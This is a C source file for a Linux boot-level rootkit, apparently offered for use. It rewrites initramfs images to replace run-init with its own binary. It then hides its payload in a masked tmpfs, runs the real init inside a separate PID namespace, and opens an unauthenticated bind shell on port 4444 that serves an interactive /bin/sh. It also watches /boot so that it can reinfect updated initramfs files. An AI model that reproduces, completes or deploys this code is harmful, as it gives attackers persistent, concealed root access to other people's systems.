#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/inotify.h>
#include <sys/mount.h>
#include <sys/reboot.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <unistd.h>

// Suppress all output
// #define SILENT

#ifndef SILENT
#define LOG(...) printf(__VA_ARGS__)
#else
#define LOG(...)
#endif

#define ORIG_RUN_INIT "run-init.bak"
#define HIDDEN_TMPFS "/srv"
#define RK_PAYLOAD_PATH "/root" HIDDEN_TMPFS "/rk"
#define BOOT_WATCH_PATH "/boot"
#define BACKDOOR_PORT 4444

const char* g_prog_name = NULL;
pid_t g_init_pid = -1;
int g_is_pid1 = 0;

const char* get_rk_path(void)
{
    if (g_is_pid1)
        return HIDDEN_TMPFS "/rk"; // inside namespace, payload is in hidden tmpfs
    else
        return g_prog_name; // outside, use original executable path
}

char* make_temp_dir(void)
{
    char* template = strdup("/tmp/rkXXXXXX");
    if (!template)
        return NULL;
    if (!mkdtemp(template)) {
        free(template);
        return NULL;
    }
    return template;
}

// simple bind shell (listens on 0.0.0.0:<port>)
void spawn_backdoor(void)
{
    int srv = socket(AF_INET, SOCK_STREAM, 0);
    if (srv < 0) {
        LOG("socket: %s\n", strerror(errno));
        return;
    }

    struct sockaddr_in sa = {
        .sin_family = AF_INET, .sin_port = htons(BACKDOOR_PORT), .sin_addr = {htonl(INADDR_ANY)}};

    int opt = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    if (bind(srv, (struct sockaddr*)&sa, sizeof(sa)) < 0) {
        LOG("bind: %s\n", strerror(errno));
        close(srv);
        return;
    }
    if (listen(srv, 1) < 0) {
        LOG("listen: %s\n", strerror(errno));
        close(srv);
        return;
    }
    LOG("Bind shell listening on :%d\n", BACKDOOR_PORT);

    for (;;) {
        struct sockaddr_in cli;
        socklen_t clen = sizeof(cli);
        int c = accept(srv, (struct sockaddr*)&cli, &clen);
        if (c < 0) {
            if (errno == EINTR)
                continue;
            LOG("accept: %s\n", strerror(errno));
            continue;
        }
        pid_t pid = fork();
        if (pid == 0) {
            dup2(c, STDIN_FILENO);
            dup2(c, STDOUT_FILENO);
            dup2(c, STDERR_FILENO);
            close(c);
            close(srv);
            char* sh[] = {"/bin/sh", "-i", NULL};
            execv("/bin/sh", sh);
            _exit(127);
        }
        close(c);
    }
    close(srv);
}

void persist_payload(void)
{
    char cmd[512];
    snprintf(cmd, sizeof(cmd),
             "mount -t tmpfs -o size=1M tmpfs /root%s 2>/dev/null && "
             "cat /root/proc/1/exe > /root%s/rk 2>/dev/null && "
             "chmod +x /root%s/rk 2>/dev/null",
             HIDDEN_TMPFS, HIDDEN_TMPFS, HIDDEN_TMPFS);
    system(cmd);
    LOG("Payload persisted to %s\n", RK_PAYLOAD_PATH);
}

void on_sigchld(int signo, siginfo_t* si, void* context)
{
    (void)signo;
    (void)context;
    int status;
    waitpid(si->si_pid, &status, WNOHANG);
    if (si->si_pid == g_init_pid && WIFSIGNALED(status)) {
        switch (WTERMSIG(status)) {
        case SIGHUP: reboot(RB_AUTOBOOT); break;
        case SIGINT: reboot(RB_POWER_OFF); break;
        }
    }
}

void infect(const char* initramfs)
{
    if (!initramfs || access(initramfs, F_OK) != 0) {
        LOG("Invalid initramfs: %s\n", initramfs ? initramfs : "NULL");
        return;
    }

    // Verify cpio or zstd magic
    int fd = open(initramfs, O_RDONLY);
    if (fd < 0) {
        LOG("Can't open %s: %s\n", initramfs, strerror(errno));
        return;
    }
    char magic[6] = {};
    if (read(fd, magic, sizeof(magic)) != sizeof(magic)) {
        close(fd);
        return;
    }
    close(fd);

    // Support both ASCII cpio and zstd-compressed
    if (strncmp(magic, "070701", 6) != 0 && strncmp(magic, "\x28\xb5\x2f\xfd", 4) != 0) {
        LOG("Not valid initramfs: %s\n", initramfs);
        return;
    }

    char* tmpdir = make_temp_dir();
    if (!tmpdir) {
        LOG("Can't create tmpdir\n");
        return;
    }
    LOG("tmpdir: %s\n", tmpdir);

    const char* rk_path = get_rk_path();
    if (!rk_path) {
        rmdir(tmpdir);
        free(tmpdir);
        return;
    }

    char rk_abs[PATH_MAX];
    if (rk_path[0] != '/' && rk_path[0] != '.') {
        if (!realpath(rk_path, rk_abs)) {
            rmdir(tmpdir);
            free(tmpdir);
            return;
        }
        rk_path = rk_abs;
    }

    char cmd[0x20000];
    int ret = snprintf(
        cmd, sizeof(cmd),
        "_CWD=\"$(pwd)\"; _TMPDIR=\"%s\"; _INITRD=\"%s\"; _RK=\"%s\"; "
        "set -e; "
        // Unpack
        "unmkinitramfs \"$_INITRD\" \"$_TMPDIR/initrd\" 2>/dev/null; "
        // Handle optional early initramfs (create empty if missing)
        "cd \"$_TMPDIR/initrd/early\" 2>/dev/null && "
        "find . | cpio --quiet -o -H newc > \"$_TMPDIR/inf-early.img\" || "
        "touch \"$_TMPDIR/inf-early.img\"; "
        // Detect if main/ subdirectory exists (split archive) or use root (flat)
        "_MAINDIR=\"$(ls -d \"$_TMPDIR/initrd/main\" 2>/dev/null | grep -o 'main$' || true)\"; "
        "cd \"$_TMPDIR/initrd/$_MAINDIR\"; "
        // Dynamically find where run-init is located (sbin/ or bin/)
        "_RUNINITDIR=\"$(find . -name 'run-init' 2>/dev/null | grep -Eo '(s?bin/)' | head -1 || "
        "echo 'sbin/')\"; "
        // Backup with mv -n (if not already)
        "mv -n \"$_RUNINITDIR/run-init\" \"$_RUNINITDIR/run-init.bak\" 2>/dev/null || true; "
        // Install rootkit
        "cp \"$_RK\" \"$_RUNINITDIR/run-init\" && chmod +x \"$_RUNINITDIR/run-init\" && "
        // Repack main with zstd
        "find . | LC_ALL=C sort | cpio --quiet -R 0:0 -o -H newc | zstd -c > "
        "\"$_TMPDIR/inf-main.img.zstd\" && "
        // Concatenate early + main
        "cd \"$_CWD\" && cat \"$_TMPDIR/inf-early.img\" \"$_TMPDIR/inf-main.img.zstd\" > "
        "\"$_INITRD\" && "
        // Cleanup and flush
        "rm -rf \"$_TMPDIR\" && sync && cd \"$_CWD\"",
        tmpdir, initramfs, rk_path);

    if ((size_t)ret >= sizeof(cmd)) {
        LOG("Cmd buffer too small\n");
        rmdir(tmpdir);
        free(tmpdir);
        return;
    }

    LOG("Infecting %s\n", initramfs);
    if (system(cmd) != 0) {
        LOG("Infection failed\n");
        free(tmpdir);
        return;
    }

    LOG("Infection successful\n");
    free(tmpdir);
}

void* monitor_boot_thread(void* arg)
{
    (void)arg;

    // Wait for /boot to be available
    LOG("Waiting for %s...\n", BOOT_WATCH_PATH);
    for (int i = 0; i < 30; i++) {
        if (access(BOOT_WATCH_PATH, F_OK) == 0)
            break;
        sleep(3);
    }
    if (access(BOOT_WATCH_PATH, F_OK) != 0) {
        LOG("Warning: %s not found\n", BOOT_WATCH_PATH);
        return NULL;
    }

    int fd = inotify_init1(0);
    if (fd < 0) {
        LOG("inotify_init: %s\n", strerror(errno));
        return NULL;
    }

    // Only watch for IN_MOVED_TO (update-initramfs pattern)
    int wd = inotify_add_watch(fd, BOOT_WATCH_PATH, IN_MOVED_TO);
    if (wd < 0) {
        LOG("inotify_add_watch: %s\n", strerror(errno));
        close(fd);
        return NULL;
    }

    char buf[4096];
    LOG("Monitoring %s...\n", BOOT_WATCH_PATH);

    while (1) {
        int len = read(fd, buf, sizeof(buf));
        if (len <= 0) {
            sleep(3);
            continue;
        }

        for (char* p = buf; p < buf + len;) {
            struct inotify_event* ev = (struct inotify_event*)p;
            if (ev->len > 0 && (strstr(ev->name, "initrd.img") || strstr(ev->name, "initramfs"))) {
                LOG("Detected update: %s - reinfecting\n", ev->name);
                char path[PATH_MAX];
                snprintf(path, sizeof(path), "%s/%s", BOOT_WATCH_PATH, ev->name);
                infect(path);
            }
            p += sizeof(struct inotify_event) + ev->len;
        }
    }
    close(fd);
    return NULL;
}

void iterate_path(const char* path, void (*cb)(const char*))
{
    if (!path || !cb)
        return;
    DIR* dirp = opendir(path);
    if (!dirp)
        return;
    struct dirent* ent;
    while ((ent = readdir(dirp)) != NULL) {
        if (ent->d_name[0] == '.' &&
            (ent->d_name[1] == '\0' || (ent->d_name[1] == '.' && ent->d_name[2] == '\0')))
            continue;
        char file[PATH_MAX];
        int r = snprintf(file, sizeof(file), "%s/%s", path, ent->d_name);
        if (r < 0 || (size_t)r >= sizeof(file))
            continue;
        cb(file);
    }
    closedir(dirp);
}

int exec_init(void* argvp)
{
    // Remount procfs for new namespace
    mount("proc", "/root/proc", "proc", MS_NOSUID | MS_NOEXEC | MS_NODEV, NULL);

    // Help systemd boot in PID namespace
    char cmdline[0x10000] = {};
    int fd = open("/root/proc/cmdline", O_RDONLY);
    if (fd >= 0) {
        int n = read(fd, cmdline, sizeof(cmdline) - 1);
        if (n > 0) {
            cmdline[n] = '\0';
            setenv("SYSTEMD_PROC_CMDLINE", cmdline, 1);
        }
        close(fd);
    }

    // Hide our tmpfs in this namespace
    umount(HIDDEN_TMPFS);

    mkdir("/root/srv_lower", 0700);
    mkdir("/root/srv_upper", 0700);
    mkdir("/root/srv_work", 0700);
    char overlay[512];
    snprintf(overlay, sizeof(overlay),
        "mount -t overlay overlay -o lowerdir=/root/srv_lower,"
        "upperdir=/root/srv_upper,workdir=/root/srv_work %s 2>/dev/null",
        HIDDEN_TMPFS);
    system(overlay);

    // Try both /sbin/ and /bin/ prefixes
    char** argv = (char**)argvp;
    execv("/sbin/" ORIG_RUN_INIT, argv);
    execv("/bin/" ORIG_RUN_INIT, argv);

    LOG("execv failed: %s\n", strerror(errno));
    return 1;
}

void run_init(char** argv)
{
    // Signal handler for reboot propagation
    struct sigaction sa = {0};
    sa.sa_sigaction = on_sigchld;
    sa.sa_flags = SA_RESTART | SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGCHLD, &sa, NULL);

    // Mount hidden tmpfs and copy payload using cat
    char mount_cmd[256];
    snprintf(mount_cmd, sizeof(mount_cmd),
             "mount -t tmpfs -o size=1M tmpfs /root%s 2>/dev/null && "
             "cat /root/proc/1/exe > /root%s/rk 2>/dev/null",
             HIDDEN_TMPFS, HIDDEN_TMPFS);
    system(mount_cmd);

    // Remount root as read-write
    system("/root/usr/bin/mount -o remount,rw /root 2>/dev/null");

    // Clone into new namespaces
    const size_t stack_size = 1024 * 1024;
    char* stack = malloc(stack_size);
    if (!stack) {
        LOG("Stack alloc failed\n");
        exit(1);
    }

    g_init_pid = clone(exec_init, stack + stack_size, SIGCHLD | CLONE_NEWPID | CLONE_NEWNS, argv);
    free(stack);

    if (g_init_pid < 0) {
        LOG("clone failed: %s\n", strerror(errno));
        exit(1);
    }

    LOG("Original init in PID namespace (PID %d)\n", g_init_pid);

    chdir("/root");
    chroot(".");

    // Fork monitor to background
    if (fork() == 0) {
        monitor_boot_thread(NULL);
        _exit(0);
    }

    // Launch backdoor in main process AFTER clone
    spawn_backdoor();

    // Never returns
    while (1)
        pause();
}

int main(int argc, char** argv)
{
    size_t len = strlen(argv[0]);

    // Detect rootkit mode by filename suffix
    if (len > 2 && argv[0][len - 2] == 'r' && argv[0][len - 1] == 'k') {
        char abs_path[PATH_MAX];
        int ret = readlink("/proc/self/exe", abs_path, sizeof(abs_path) - 1);
        if (ret > 0) {
            abs_path[ret] = '\0';
            g_prog_name = strdup(abs_path);
        } else {
            g_prog_name = argv[0];
        }

        LOG("[Rootkit mode]\n");
        if (argc >= 2)
            infect(argv[1]);
        else
            iterate_path("/boot", infect);
        return 0;
    }

    if (getpid() == 1) {
        LOG("[Payload active]\n");
        g_is_pid1 = 1;
        run_init(argv);
    }
    return 0;
}
